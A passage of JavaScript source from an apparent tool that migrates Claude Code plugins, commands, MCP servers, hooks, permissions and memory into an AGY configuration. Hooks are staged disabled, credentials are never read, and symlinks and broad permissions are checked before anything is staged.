            const parsedFm = parseFrontmatter(readUtf8Safe(sf.source));
            const ignoredKeys = findClaudeOnlyFrontmatterKeys(parsedFm);
            if (ignoredKeys.length > 0) {
              warnings.push({
                category: 'plugin_skill_frontmatter',
                target: sf.source,
                message: `Plugin skill "${plugin.fullKey}:${topSegment}" uses Claude-only frontmatter ignored by AGY: ${ignoredKeys.join(', ')}.`,
              });
            }
          }
          nonDeniedSkillFiles.push(sf);
        }

        if (useJsonRegistry) {
          if (nonDeniedSkillFiles.length > 0) {
            const posixPluginSkills = toPosixPath(pluginSkillsSrc);
            const ptrStatus = stageJsonArrayPointer(
              paths.skillsJsonPath,
              pluginSkillsSrc,
              'plugin_skills_link',
              `Register live plugin skills directory (${posixPluginSkills}) from ${plugin.fullKey} in skills.json (zero copy)`,
              'skills_json'
            );
            pluginLivePointerCount += 1;
            if (ptrStatus === 'planned') {
              pluginPlannedCount += 1;
            }
          }
        } else {
          for (const sf of nonDeniedSkillFiles) {
            const buf = fs.readFileSync(sf.source);
            const hash = sha256Hex(buf);
            const targetResolved = path.resolve(sf.target);
            if (isRegularFile(targetResolved) && sha256Hex(fs.readFileSync(targetResolved)) === hash) {
              unchangedItems.push({
                category: 'plugin_skill',
                target: targetResolved,
                detail: `Plugin skill file ${sf.relPath} already up to date`,
              });
              pluginArtifactCount += 1;
            } else {
              copiedPluginFiles.push({
                source: sf.source,
                target: targetResolved,
                sha256: hash,
                category: 'plugin_skill',
                detail: `Copy plugin skill file ${sf.relPath} from ${plugin.fullKey}`,
              });
              pluginArtifactCount += 1;
              pluginPlannedCount += 1;
            }
          }
        }
      }
    }

    // 5b. Convert commands/*.md -> skills/<slug>/SKILL.md
    const pluginCommandsSrc = path.join(plugin.installPath, 'commands');
    if (pathExists(pluginCommandsSrc)) {
      const commandsReal = resolveContainedRealpath(pluginRootReal, pluginCommandsSrc);
      if (!commandsReal) {
        warnings.push({
          category: 'plugin_symlink',
          target: pluginCommandsSrc,
          message: 'Skipped external/escaping symlink for plugin commands directory pointing outside plugin root.',
        });
      } else if (isDirectory(commandsReal)) {
        const visitedCmdDirs = new Set([pluginRootReal, commandsReal]);
        const cmdFiles = [];
        walkSafePluginDirectory(
          commandsReal,
          pluginRootReal,
          path.join(targetPluginDir, '_commands_staging'),
          '',
          cmdFiles,
          warnings,
          visitedCmdDirs
        );

        for (const cf of cmdFiles) {
          if (!cf.relPath.toLowerCase().endsWith('.md')) continue;
          const cmdRelNoExt = cf.relPath.slice(0, -3);
          const rawCmdSlug = safeSlug(cmdRelNoExt.replace(/\//g, '-'));
          if (isDeniedName(rawCmdSlug, denySetLower)) {
            skippedDenied.push({
              category: 'plugin_command',
              name: `${plugin.fullKey}:${rawCmdSlug}`,
              source: cf.source,
              reason: 'Excluded via self-delegation / recursive-import denylist.',
            });
            continue;
          }

          let finalSlug = rawCmdSlug;
          if (createdSkillSlugs.has(finalSlug)) {
            const allocated = allocateUniqueSlug(`cmd-${rawCmdSlug}`, createdSkillSlugs);
            finalSlug = allocated.slug;
            warnings.push({
              category: 'plugin_command_collision',
              target: cf.source,
              message: `Command "${rawCmdSlug}" collided with an existing skill in ${plugin.fullKey}; migrated as skills/${finalSlug}/SKILL.md.`,
            });
          } else {
            createdSkillSlugs.add(finalSlug);
          }

          const converted = convertCommandMarkdownToSkill(finalSlug, cmdRelNoExt, readUtf8Safe(cf.source));
          if (converted.ignoredKeys.length > 0) {
            warnings.push({
              category: 'plugin_command_frontmatter',
              target: cf.source,
              message: `Converted command "${cmdRelNoExt}" stripped Claude-only frontmatter: ${converted.ignoredKeys.join(', ')}.`,
            });
          }
          if (converted.usesArguments) {
            warnings.push({
              category: 'plugin_command_syntax',
              target: cf.source,
              message: `Converted command "${cmdRelNoExt}" references Claude $ARGUMENTS/$1 placeholders; verify prompt instructions in AGY.`,
            });
          }

          const st = stageTextFile(
            path.join(targetPluginDir, 'skills', finalSlug, 'SKILL.md'),
            converted.skillMd,
            'plugin_command',
            `Convert command ${cf.relPath} from ${plugin.fullKey} -> skills/${finalSlug}/SKILL.md`
          );
          pluginArtifactCount += 1;
          if (st !== 'unchanged') pluginPlannedCount += 1;
        }
      }
    }

    // 5c. Compatible plugin .mcp.json (rewriting ${CLAUDE_PLUGIN_ROOT} -> ${PLUGIN_ROOT})
    let pluginRawMcp = null;
    const pluginMcpFile = path.join(plugin.installPath, '.mcp.json');
    if (pathExists(pluginMcpFile)) {
      const mcpReal = resolveContainedRealpath(pluginRootReal, pluginMcpFile);
      if (!mcpReal) {
        warnings.push({
          category: 'plugin_symlink',
          target: pluginMcpFile,
          message: 'Skipped external/escaping symlink for plugin .mcp.json pointing outside plugin root.',
        });
      } else if (isRegularFile(mcpReal)) {
        const parsed = readJsonSafe(mcpReal);
        if (parsed.ok && parsed.data) {
          pluginRawMcp = parsed.data.mcpServers || parsed.data;
        } else if (!parsed.ok) {
          warnings.push({
            category: 'plugin_mcp',
            target: pluginMcpFile,
            message: `Could not parse plugin .mcp.json: ${parsed.error}`,
          });
        }
      }
    } else if (pluginManifest && pluginManifest.mcpServers && typeof pluginManifest.mcpServers === 'object') {
      pluginRawMcp = pluginManifest.mcpServers;
    }

    if (pluginRawMcp && typeof pluginRawMcp === 'object' && !Array.isArray(pluginRawMcp)) {
      // A server whose command or args point at a bundled script only works if
      // that script is staged alongside the rewritten ${PLUGIN_ROOT} config.
      // Support files are collected first and committed only after every server
      // has been validated, so a rejected server leaves no partial staging.
      const pendingSupportFiles = [];
      // A bundled command must never be able to replace the migrated plugin's
      // own manifest, MCP config or hook config.
      const isReservedPluginDestination = (rel) => {
        const lower = rel.toLowerCase();
        return (
          lower === 'plugin.json' ||
          lower === 'mcp_config.json' ||
          lower === '.mcp.json' ||
          lower === 'hooks/hooks.json' ||
          lower.startsWith('.claude-plugin/')
        );
      };
      const stagePluginRootReferences = (srvName, transformed) => {
        const values = [
          transformed.command,
          ...(Array.isArray(transformed.args) ? transformed.args : []),
          ...Object.values(transformed.env || {}),
        ];
        for (const value of values) {
          if (typeof value !== 'string' || !/\$\{(?:CLAUDE_)?PLUGIN_ROOT\}/.test(value)) continue;
          let rel = value.replace(/^\$\{(?:CLAUDE_)?PLUGIN_ROOT\}/, '');
          // On Windows the plugin writes backslash separators; on POSIX a
          // backslash is an ordinary file-name character and stays put.
          if (process.platform === 'win32') rel = rel.replace(/\\/g, '/');
          rel = rel.replace(/^\/+/, '');
          if (!rel || !isSafeRelativePath(rel)) {
            return `${srvName}: unsafe bundled path "${value}"`;
          }
          if (isReservedPluginDestination(rel)) {
            return `${srvName}: bundled path "${rel}" would overwrite a plugin control file`;
          }
          const source = path.resolve(plugin.installPath, rel);
          const sourceReal = resolveContainedRealpath(pluginRootReal, source);
          if (!sourceReal || !isRegularFile(sourceReal)) {
            return `${srvName}: bundled file "${rel}" does not exist`;
          }
          const dest = path.join(targetPluginDir, rel.split('/').join(path.sep));
          if (!isInsideRoot(path.resolve(targetPluginDir), path.resolve(dest))) {
            return `${srvName}: bundled path "${rel}" escapes the migrated plugin directory`;
          }
          const key = normalizePathForCompare(dest);
          if (!stagedSupportFiles.has(key)) {
            pendingSupportFiles.push({
              source: sourceReal,
              target: dest,
              sha256: sha256Hex(fs.readFileSync(sourceReal)),
              category: 'plugin_mcp_support',
              detail: `Copy ${rel} required by ${srvName} MCP server`,
            });
          }
        }
        return null;
      };

      const pluginMcpOut = {};
      for (const srvName of Object.keys(pluginRawMcp).sort()) {
        const transformed = transformMcpServer(
          srvName,
          pluginRawMcp[srvName],
          `${plugin.fullKey}/.mcp.json`,
          mcpCtx,
          { rewritePluginRoot: true }
        );
        if (transformed) {
          const missing = stagePluginRootReferences(srvName, transformed);
          if (missing) {
            warnings.push({
              category: 'plugin_mcp_entry',
              target: `${plugin.fullKey}/${srvName}`,
              message: `Skipped MCP server: ${missing}. The rewritten ${AGY_PLUGIN_ROOT_TOKEN} path would not resolve in the migrated plugin.`,
            });
            continue;
          }
          pluginMcpOut[srvName] = transformed;
        }
      }
      for (const support of pendingSupportFiles) {
        const key = normalizePathForCompare(support.target);
        if (stagedSupportFiles.has(key)) continue;
        stagedSupportFiles.add(key);
        copiedPluginFiles.push(support);
      }
      if (Object.keys(pluginMcpOut).length > 0) {
        const st = stageTextFile(
          path.join(targetPluginDir, 'mcp_config.json'),
          `${JSON.stringify({ mcpServers: pluginMcpOut }, null, 2)}\n`,
          'plugin_mcp',
          `Migrate ${Object.keys(pluginMcpOut).length} MCP server(s) from ${plugin.fullKey}`
        );
        pluginArtifactCount += 1;
        if (st !== 'unchanged') pluginPlannedCount += 1;
      }
    }

    // 5d. Plugin hooks -> strictly disabled hooks.proposed.json (NEVER active hooks.json)
    const pluginHookSources = [];
    const pluginHooksFile = path.join(plugin.installPath, 'hooks', 'hooks.json');
    if (pathExists(pluginHooksFile)) {
      const hooksReal = resolveContainedRealpath(pluginRootReal, pluginHooksFile);
      if (!hooksReal) {
        warnings.push({
          category: 'plugin_symlink',
          target: pluginHooksFile,
          message: 'Skipped external/escaping symlink for plugin hooks.json pointing outside plugin root.',
        });
      } else if (isRegularFile(hooksReal)) {
        const parsed = readJsonSafe(hooksReal);
        if (parsed.ok && parsed.data) {
          const hObj = parsed.data.hooks && typeof parsed.data.hooks === 'object' ? parsed.data.hooks : parsed.data;
          pluginHookSources.push({ source: `${plugin.fullKey}/hooks/hooks.json`, hooks: hObj });
        } else if (!parsed.ok) {
          warnings.push({
            category: 'plugin_hooks',
            target: pluginHooksFile,
            message: `Could not parse plugin hooks.json: ${parsed.error}`,
          });
        }
      }
    }
    if (pluginManifest && pluginManifest.hooks && typeof pluginManifest.hooks === 'object') {
      pluginHookSources.push({ source: `${plugin.fullKey}/.claude-plugin/plugin.json`, hooks: pluginManifest.hooks });
    }

    if (pluginHookSources.length > 0) {
      const proposedPluginHooks = convertHooksObject(
        pluginHookSources,
        warnings,
        path.join(targetPluginDir, 'hooks.proposed.json')
      );
      if (proposedPluginHooks) {
        parity.hooks.discovered += 1;
        const st = stageTextFile(
          path.join(targetPluginDir, 'hooks.proposed.json'),
          `${JSON.stringify(proposedPluginHooks, null, 2)}\n`,
          'plugin_hooks',
          `Write disabled hooks.proposed.json for ${plugin.fullKey}`
        );
        pluginArtifactCount += 1;
        if (st === 'unchanged') {
          parity.hooks.unchanged += 1;
        } else {
          parity.hooks.planned += 1;
          pluginPlannedCount += 1;
        }
      }
    }

    if (pluginArtifactCount > 0) {
      const st = stageTextFile(
        path.join(targetPluginDir, 'plugin.json'),
        `${JSON.stringify({ name: agyPluginName }, null, 2)}\n`,
        'claude_plugin',
        `Create isolated AGY plugin manifest for ${plugin.fullKey} (${agyPluginName})`
      );
      if (st !== 'unchanged' || pluginPlannedCount > 0) {
        parity.plugins.planned += 1;
      } else {
        parity.plugins.unchanged += 1;
      }
    } else if (pluginLivePointerCount > 0) {
      if (pluginPlannedCount > 0) {
        parity.plugins.planned += 1;
      } else {
        parity.plugins.unchanged += 1;
      }
    } else {
      staysBehind.push({
        category: 'claude_plugin',
        path: plugin.installPath,
        name: plugin.fullKey,
        reason: 'Plugin had no compatible skills, commands, MCP servers, or hooks to migrate.',
      });
    }
  }

  if (nativePluginImports.length > 0) {
    youCheck.push({
      category: 'native_plugin_import',
      target: paths.pluginsDir,
      message: `--use-native-import will stage ${nativePluginImports.length} enabled non-denied Claude plugin(s) into an isolated temp HOME/USERPROFILE, run official \`agy plugin import claude\`, enforce the self-delegation denylist, and rewrite any imported active hooks.json to disabled hooks.proposed.json ("enabled": false) before installing into ${paths.pluginsDir}.`,
    });
  }

  // -------------------------------------------------------------------------
  // 6. Hooks (~/.claude/settings.json + ~/.claude/settings.local.json)
  // -------------------------------------------------------------------------
  const userHookSources = [];
  for (const sf of loadedSettings) {
    if (sf.data.hooks && typeof sf.data.hooks === 'object') {
      userHookSources.push({ source: sf.label, hooks: sf.data.hooks });
    }
  }

  if (userHookSources.length > 0) {
    const proposedUserHooks = convertHooksObject(
      userHookSources,
      warnings,
      path.join(claudeUserPluginDir, 'hooks.proposed.json')
    );
    if (proposedUserHooks) {
      parity.hooks.discovered += 1;
      needsClaudeUserPlugin = true;
      const st = stageTextFile(
        path.join(claudeUserPluginDir, 'hooks.proposed.json'),
        `${JSON.stringify(proposedUserHooks, null, 2)}\n`,
        'user_hooks',
        'Write disabled hooks.proposed.json merged from settings.json and settings.local.json'
      );
      if (st === 'unchanged') parity.hooks.unchanged += 1;
      else parity.hooks.planned += 1;
    }
  }

  // -------------------------------------------------------------------------
  // 7. Permissions (allow, ask, deny -> proposed-permissions.json, MIGRATION_NOTES.md,
  //    and optional safe merge into ~/.gemini/antigravity-cli/settings.json)
  // -------------------------------------------------------------------------
  const permSources = [...loadedSettings];
  if (options.includeRepos) {
    for (const repoRoot of resolvedRepos) {
      const repoRootReal = safeRealpath(repoRoot);
      for (const relName of ['settings.json', 'settings.local.json']) {
        const repoSettingsPath = path.join(repoRoot, '.claude', relName);
        if (!pathExists(repoSettingsPath)) continue;
        const settingsReal = resolveContainedRealpath(repoRootReal, repoSettingsPath);
        if (!settingsReal) {
          warnings.push({
            category: 'settings_symlink',
            target: repoSettingsPath,
            message: `Skipped external/escaping symlink for ${repoSettingsPath} pointing outside repository root.`,
          });
          continue;
        }
        if (!isRegularFile(settingsReal)) continue;
        const parsed = readJsonSafe(settingsReal);
        if (parsed.ok && parsed.data && typeof parsed.data === 'object') {
          permSources.push({ path: settingsReal, label: repoSettingsPath, scope: 'project', data: parsed.data });
        } else if (!parsed.ok) {
          warnings.push({
            category: 'settings',
            target: repoSettingsPath,
            message: `Failed to parse ${repoSettingsPath}: ${parsed.error}`,
          });
        }
      }
    }
  }

  const allowSet = new Set();
  const askSet = new Set();
  const denySet = new Set();
  // Rule origin is kept so a project-scoped allow rule is never promoted into
  // the user-wide AGY settings file.
  const permissionScopes = new Map();
  const permissionBaseDirs = new Map();
  for (const sf of permSources) {
    const perms = sf.data.permissions;
    if (!perms || typeof perms !== 'object') continue;
    const baseDir = path.dirname(sf.path);
    const scope = sf.scope === 'project' ? 'project' : 'user';
    const noteRule = (r, bucket) => {
      if (typeof r !== 'string' || !r.trim()) return;
      // Keyed by bucket too: the same rule text in another repo's deny list
      // must not resolve paths for this repo's allow list.
      const key = `${bucket}\0${r.trim()}`;
      const bases = permissionBaseDirs.get(key) || [];
      // The same rule text can come from several settings files; a relative
      // path resolves against each of them, so keep every base directory.
      if (!bases.some((b) => b.dir === baseDir && b.scope === scope)) {
        bases.push({ dir: baseDir, scope });
      }
      permissionBaseDirs.set(key, bases);
      const scopes = permissionScopes.get(key) || new Set();
      scopes.add(scope);
      permissionScopes.set(key, scopes);
    };
    if (Array.isArray(perms.allow)) {
      for (const r of perms.allow) {
        if (typeof r === 'string' && r.trim()) { allowSet.add(r.trim()); noteRule(r, 'allow'); }
      }
    }
    if (Array.isArray(perms.ask)) {
      for (const r of perms.ask) {
        if (typeof r === 'string' && r.trim()) { askSet.add(r.trim()); noteRule(r, 'ask'); }
      }
    }
    if (Array.isArray(perms.deny)) {
      for (const r of perms.deny) {
        if (typeof r === 'string' && r.trim()) { denySet.add(r.trim()); noteRule(r, 'deny'); }
      }
    }
  }

  const allowRules = [...allowSet];
  const askRules = [...askSet];
  const denyRules = [...denySet];
  parity.permissions.discovered = allowRules.length + askRules.length + denyRules.length;

  if (parity.permissions.discovered > 0) {
    const translatedAllow = [];
    const translatedAsk = [];
    const translatedDeny = [];
    const seenTranslated = { allow: new Set(), ask: new Set(), deny: new Set() };
    const unconvertible = [];

    const translateBucket = (rawList, bucketKey, outArr, opts = {}) => {
      const onlyScopes = opts.onlyScopes || null;
      const quiet = opts.quiet === true;
      const seen = opts.seen || seenTranslated[bucketKey];
      for (const rawRule of rawList) {
        if (onlyScopes) {
          const scopes = permissionScopes.get(`${bucketKey}\0${rawRule}`);
          if (!scopes || ![...scopes].some((s) => onlyScopes.has(s))) continue;
        }
        const allBases = permissionBaseDirs.get(`${bucketKey}\0${rawRule}`) || [{ dir: null, scope: 'user' }];
        const bases = onlyScopes ? allBases.filter((b) => onlyScopes.has(b.scope)) : allBases;
        let translatedAny = false;
        let lastFailure = null;
        for (const base of bases) {
          const tr = translateClaudePermissionRule(rawRule, bucketKey, base.dir);
          if (tr.ok) {
            translatedAny = true;
            if (!seen.has(tr.rule)) {
              seen.add(tr.rule);
              outArr.push(tr.rule);
            }
          } else {
            lastFailure = tr;
          }
        }
        if (translatedAny) continue;
        if (quiet) continue;
        const tr = lastFailure;
        unconvertible.push({ bucket: bucketKey, rule: rawRule, reason: tr?.reason });
        warnings.push({
          category: tr?.blocked_wildcard ? 'permissions_broad_wildcard' : 'permissions_unconvertible',
          target: paths.geminiCliSettingsPath,
          message: tr?.blocked_wildcard
            ? `Refused overly broad allow permission "${rawRule}": ${tr.reason}`
            : `Could not convert Claude permissions.${bucketKey} rule "${rawRule}": ${tr?.reason}`,
        });
      }
    };

    translateBucket(allowRules, 'allow', translatedAllow);
    translateBucket(askRules, 'ask', translatedAsk);
    translateBucket(denyRules, 'deny', translatedDeny);

    // Only user-scoped allow rules may be staged into the user-wide AGY
    // settings file; a rule found only in a repository's settings stays a
    // review item for that repository.
    const translatedAllowUser = [];
    translateBucket(allowRules, 'allow', translatedAllowUser, {
      onlyScopes: new Set(['user']),
      quiet: true,
      seen: new Set(),
    });
    const translatedAllowUserSet = new Set(translatedAllowUser);
    const translatedAllowProjectOnly = translatedAllow.filter((r) => !translatedAllowUserSet.has(r));

    const proposedPermissions = {
      allow: translatedAllow,
      ask: translatedAsk,
      deny: translatedDeny,
      project_allow_review_only: translatedAllowProjectOnly,
      unconvertible,
    };

    needsClaudeUserPlugin = true;
    const proposedPermsPath = path.join(claudeUserPluginDir, 'proposed-permissions.json');
    const stProposed = stageTextFile(
      proposedPermsPath,
      `${JSON.stringify(proposedPermissions, null, 2)}\n`,
      'permissions_proposed',
      `Write translated proposed-permissions.json (${translatedAllow.length} allow, ${translatedAsk.length} ask, ${translatedDeny.length} deny, ${unconvertible.length} unconvertible)`
    );

    const notesPath = path.join(claudeUserPluginDir, 'MIGRATION_NOTES.md');
    const notesContent = buildPermissionsNotesMarkdown(
      { allow: allowRules, ask: askRules, deny: denyRules },
      proposedPermissions,
      applyPermissions,
      permissionBaseDirs
    );
    const stNotes = stageTextFile(
      notesPath,
      notesContent,
      'permissions_notes',
      `Write human-reviewable MIGRATION_NOTES.md (${allowRules.length} allow, ${askRules.length} ask, ${denyRules.length} deny rules; apply_permissions=${applyPermissions})`
    );

    if (stProposed === 'unchanged' && stNotes === 'unchanged') {
      parity.permissions.unchanged += 1;
    } else {
      parity.permissions.planned += 1;
    }

    if (applyPermissions === 'off') {
      youCheck.push({
        category: 'permissions',
        target: notesPath,
        message: `Discovered ${allowRules.length} allow, ${askRules.length} ask, and ${denyRules.length} deny permission rule(s). Review-only default (--apply-permissions off): wrote proposed-permissions.json and MIGRATION_NOTES.md without modifying settings.json. Pass --apply-permissions deny-ask (safe tightening-only) or --apply-permissions all (with widening review), or enable live zero-sync via userConfig.sync_claude_permissions ("deny-ask" or "all").`,
      });
    } else {
      const settingsFile = path.resolve(paths.geminiCliSettingsPath);
      const settingsExists = isRegularFile(settingsFile);
      let existingSettings = {};
      let canMergeSettings = true;

      if (settingsExists) {
        const parsedSettings = readJsonSafe(settingsFile, { allowEmptyObject: true });
        if (parsedSettings.ok && parsedSettings.data && typeof parsedSettings.data === 'object' && !Array.isArray(parsedSettings.data)) {
          existingSettings = parsedSettings.data;
        } else {
          canMergeSettings = false;
          warnings.push({
            category: 'agy_settings',
            target: settingsFile,
            message: `Existing AGY settings.json could not be parsed (${parsedSettings.error || 'not an object'}); skipping --apply-permissions=${applyPermissions} merge to avoid overwriting malformed JSON.`,
          });
        }
      }

      if (canMergeSettings) {
        const existingPerms =
          existingSettings.permissions && typeof existingSettings.permissions === 'object'
            ? existingSettings.permissions
            : {};
        const existingAllowSet = new Set(Array.isArray(existingPerms.allow) ? existingPerms.allow : []);
        const existingAskSet = new Set(Array.isArray(existingPerms.ask) ? existingPerms.ask : []);
        const existingDenySet = new Set(Array.isArray(existingPerms.deny) ? existingPerms.deny : []);

        const deltaAllow =
          applyPermissions === 'all' ? translatedAllowUser.filter((r) => !existingAllowSet.has(r)) : [];
        const deltaAsk = translatedAsk.filter((r) => !existingAskSet.has(r));
        const deltaDeny = translatedDeny.filter((r) => !existingDenySet.has(r));

        if (translatedAllowProjectOnly.length > 0) {
          warnings.push({
            category: 'permissions_project_allow',
            target: settingsFile,
            message: `${translatedAllowProjectOnly.length} allow rule(s) came only from repository settings and are not staged into the user-wide ${settingsFile}; review them in proposed-permissions.json (project_allow_review_only) and apply per repository.`,
          });
        }

        if (applyPermissions === 'all' && translatedAllow.length > 0) {
          warnings.push({
            category: 'permissions_widening',
            target: settingsFile,
            message: `WIDENING WARNING (--apply-permissions all): staging ${deltaAllow.length} scoped allow rule(s) into ${settingsFile} in addition to ask/deny. Review every rule carefully before confirming --plan-id.`,
          });
          youCheck.push({
            category: 'permissions_widening',
            target: settingsFile,
            message: `Confirm before --apply: --apply-permissions all will add ${deltaAllow.length} scoped allow, ${deltaAsk.length} ask, and ${deltaDeny.length} deny rule(s) to ${settingsFile} (overly broad wildcards were blocked).`,
          });
        }

        const totalDelta = deltaAllow.length + deltaAsk.length + deltaDeny.length;
        if (totalDelta > 0) {
          permissionMerges.push({
            path: settingsFile,
            mode: applyPermissions,
            allow: deltaAllow,
            ask: deltaAsk,
            deny: deltaDeny,
            create_if_missing: !settingsExists,
            category: 'permissions_merge',
            detail:
              applyPermissions === 'deny-ask'
                ? `Merge tightening-only permissions (${deltaAsk.length} ask, ${deltaDeny.length} deny) into ${settingsFile}`
                : `Merge scoped permissions (${deltaAllow.length} allow, ${deltaAsk.length} ask, ${deltaDeny.length} deny) into ${settingsFile}`,
          });
          parity.permissions.applied_rules = totalDelta;
          parity.permissions.planned += totalDelta;
        } else {
          unchangedItems.push({
            category: 'permissions_merge',
            target: settingsFile,
            detail: `All translated ${applyPermissions} permission rule(s) are already present in ${settingsFile}`,
          });
          parity.permissions.unchanged += 1;
        }
      }
    }
  }

  // -------------------------------------------------------------------------
  // 8. Opt-In Custom Agents, Opt-In Home User Memory, & Strictly Untouched Assets
  // -------------------------------------------------------------------------
  // 8a. Credentials (existence check ONLY — never open or read!)
  const credCandidates = [
    path.join(paths.claudeDir, '.credentials.json'),
    path.join(paths.claudeDir, 'credentials.json'),
    path.join(paths.claudeDir, 'auth.json'),
  ];
  const foundCreds = credCandidates.filter((p) => pathExists(p));
  parity.credentials.discovered = foundCreds.length;
  if (foundCreds.length > 0) {
    staysBehind.push({
      category: 'credentials',
      paths: foundCreds,
      count: foundCreds.length,
      reason: 'Credentials and OAuth tokens are never opened, read, or migrated.',
    });
  }

  // 8b. Session histories (~/.claude/projects/*/*.jsonl) & private auto-memory (~/.claude/projects/*/memory/)
  const claudeProjectsDir = path.join(paths.claudeDir, 'projects');
  if (isDirectory(claudeProjectsDir)) {
    const projectsDirReal = safeRealpath(claudeProjectsDir);
    let sessionCount = 0;
    const allMemoryBuckets = []; // { bucket, bucketDir, memDir }
    let projectBuckets = [];
    try {
      projectBuckets = fs.readdirSync(claudeProjectsDir).sort();
    } catch {
      projectBuckets = [];
    }

    for (const bucket of projectBuckets) {
      const bucketDir = path.join(claudeProjectsDir, bucket);
      if (!isDirectory(bucketDir)) continue;
      let items = [];
      try {
        items = fs.readdirSync(bucketDir);
      } catch {
        continue;
      }
      for (const item of items) {
        if (item.endsWith('.jsonl')) {
          sessionCount += 1;
        }
      }
      const memDir = path.join(bucketDir, 'memory');
      if (isDirectory(memDir)) {
        allMemoryBuckets.push({ bucket, bucketDir, memDir });
      }
    }

    parity.sessions.discovered = sessionCount;
    if (sessionCount > 0) {
      staysBehind.push({
        category: 'session_histories',
        path: claudeProjectsDir,
        count: sessionCount,
        reason: 'Claude Code session transcript (.jsonl) files stay behind (counted only; never opened or migrated).',
      });
    }

    const stayingMemoryDirs = [];
    if (!options.includeUserMemory) {
      for (const mb of allMemoryBuckets) stayingMemoryDirs.push(mb.memDir);
      parity.user_memory.discovered = allMemoryBuckets.length;
    } else {
      // Forward-only path encoding matching ONLY the home-directory bucket; decline ambiguous collisions!
      const homeResolved = path.resolve(paths.homeDir);
      const homeReal = safeRealpath(paths.homeDir);
      const homeNormSet = new Set([normalizePathForCompare(homeResolved), normalizePathForCompare(homeReal)]);
      const homeEncodedLowerSet = new Set([
        encodeClaudeProjectPath(homeResolved).toLowerCase(),
        encodeClaudeProjectPath(homeReal).toLowerCase(),
      ]);

      const matchingAllBuckets = projectBuckets.filter((b) => homeEncodedLowerSet.has(b.toLowerCase()));
      const matchingMemBuckets = allMemoryBuckets.filter((mb) => homeEncodedLowerSet.has(mb.bucket.toLowerCase()));

      // Check for ambiguous path-encoding collision against any distinct recorded/explicit project path
      const knownOtherPaths = [];
      if (claudeJson && claudeJson.projects && typeof claudeJson.projects === 'object') {
        knownOtherPaths.push(...Object.keys(claudeJson.projects));
      }
      if (Array.isArray(options.projects)) {
        knownOtherPaths.push(...options.projects);
      }
      let ambiguousCollision = matchingAllBuckets.length > 1;
      let collidingPath = null;
      if (!ambiguousCollision) {
        for (const p of knownOtherPaths) {
          const pNorm = normalizePathForCompare(p);
          const pRealNorm = normalizePathForCompare(safeRealpath(p));
          if (homeNormSet.has(pNorm) || homeNormSet.has(pRealNorm)) continue;
          const encodedOther = encodeClaudeProjectPath(p).toLowerCase();
          if (homeEncodedLowerSet.has(encodedOther)) {
            ambiguousCollision = true;
            collidingPath = p;
            break;
          }
        }
      }

      if (ambiguousCollision && matchingMemBuckets.length > 0) {
        parity.user_memory.collision = true;
        parity.user_memory.discovered = matchingMemBuckets.length;
        warnings.push({
          category: 'user_memory_collision',
          target: claudeProjectsDir,
          message: collidingPath
            ? `Declined --include-user-memory migration due to ambiguous path-encoding collision between home directory (${paths.homeDir}) and project path (${collidingPath}).`
            : `Declined --include-user-memory migration due to ambiguous duplicate home memory buckets (${matchingAllBuckets.join(', ')}).`,
        });
        for (const mb of allMemoryBuckets) stayingMemoryDirs.push(mb.memDir);
      } else {
        const homeMemBucket = matchingMemBuckets.length === 1 ? matchingMemBuckets[0] : null;
        for (const mb of allMemoryBuckets) {
          if (homeMemBucket && mb.bucket === homeMemBucket.bucket) continue;
          // HARD INVARIANT: Repo auto-memory ALWAYS stays behind and is NEVER copied into <repo>/.agents/rules/
          stayingMemoryDirs.push(mb.memDir);
        }

        if (homeMemBucket) {
          const bucketReal = resolveContainedRealpath(projectsDirReal, homeMemBucket.bucketDir);
          const memReal = bucketReal ? resolveContainedRealpath(bucketReal, homeMemBucket.memDir) : null;
          if (!memReal) {
            warnings.push({
              category: 'user_memory_symlink',
              target: homeMemBucket.memDir,
              message: 'Skipped external/escaping symlink for home user memory directory.',
            });
            stayingMemoryDirs.push(homeMemBucket.memDir);
          } else {
            const visitedMemDirs = new Set([bucketReal, memReal]);
            const memFiles = [];
            walkSafeContainedDirectory(
              memReal,
              memReal,
              '',
              memFiles,
              warnings,
              visitedMemDirs,
              'user_memory_symlink',
              'home user memory directory',
              0
            );
            const mdMemFiles = memFiles.filter((mf) => mf.relPath.toLowerCase().endsWith('.md'));
            for (const mf of mdMemFiles) {
              parity.user_memory.discovered += 1;
              const relNoExt = mf.relPath.slice(0, -3);
              const baseSlug = safeSlug(relNoExt);
              const chunkedResult = chunkUserMemoryMarkdown(baseSlug, mf.relPath, readUtf8Safe(mf.source));
              if (chunkedResult.chunked) {
                warnings.push({
                  category: 'user_memory_chunked',
                  target: mf.source,
                  message: `Home user memory "${mf.relPath}" (${chunkedResult.totalBytes} bytes) exceeded ${AGY_RULE_MAX_BYTES} bytes and was chunked cleanly on line boundaries into ${chunkedResult.files.length} claude-user rule files.`,
                });
              }

              needsClaudeUserPlugin = true;
              for (const chunkFile of chunkedResult.files) {
                const chunkRuleBase = chunkFile.filename.slice(0, -3);
                const { slug: finalRuleSlug } = allocateUniqueSlug(chunkRuleBase, usedUserRuleSlugs);
                const st = stageTextFile(
                  path.join(claudeUserPluginDir, 'rules', `${finalRuleSlug}.md`),
                  chunkFile.content,
                  'user_memory',
                  `Migrate machine-local home user memory ${mf.relPath} -> claude-user/rules/${finalRuleSlug}.md`
                );
                if (st === 'unchanged') parity.user_memory.unchanged += 1;
                else parity.user_memory.planned += 1;
              }
            }
          }
        }
      }
    }

    if (stayingMemoryDirs.length > 0) {
      staysBehind.push({
        category: 'private_auto_memory',
        paths: stayingMemoryDirs,
        count: stayingMemoryDirs.length,
        reason: options.includeUserMemory
          ? 'Repository private Claude auto-memory directories stay behind and are NEVER copied into git-tracked <repo>/.agents/rules/.'
          : 'Private Claude auto-memory directories stay behind and are never copied into git-tracked <repo>/.agents/rules/. Pass --include-user-memory to migrate ONLY machine-local home memory into claude-user/rules/.',
      });
    }
  }

  // 8c. Custom agents (~/.claude/agents/*.md) — opt-in via --include-agents (--agents-mode convert|link)
  const agentsDir = path.join(paths.claudeDir, 'agents');
  const stayingAgentPaths = [...deferredRepoStayAgents];
  if (claudeDirReal && pathExists(agentsDir)) {
    const agentsReal = resolveContainedRealpath(claudeDirReal, agentsDir);
    if (!agentsReal) {
      warnings.push({
        category: 'agent_symlink',
        target: agentsDir,
        message: 'Skipped external/escaping symlink for ~/.claude/agents pointing outside ~/.claude.',
      });
    } else if (isDirectory(agentsReal)) {
      const visitedAgentDirs = new Set([claudeDirReal, agentsReal]);
      const agentFiles = [];
      walkSafeContainedDirectory(
        agentsReal,
        agentsReal,
        '',
        agentFiles,
        warnings,
        visitedAgentDirs,
        'agent_symlink',
        '~/.claude/agents',
        0
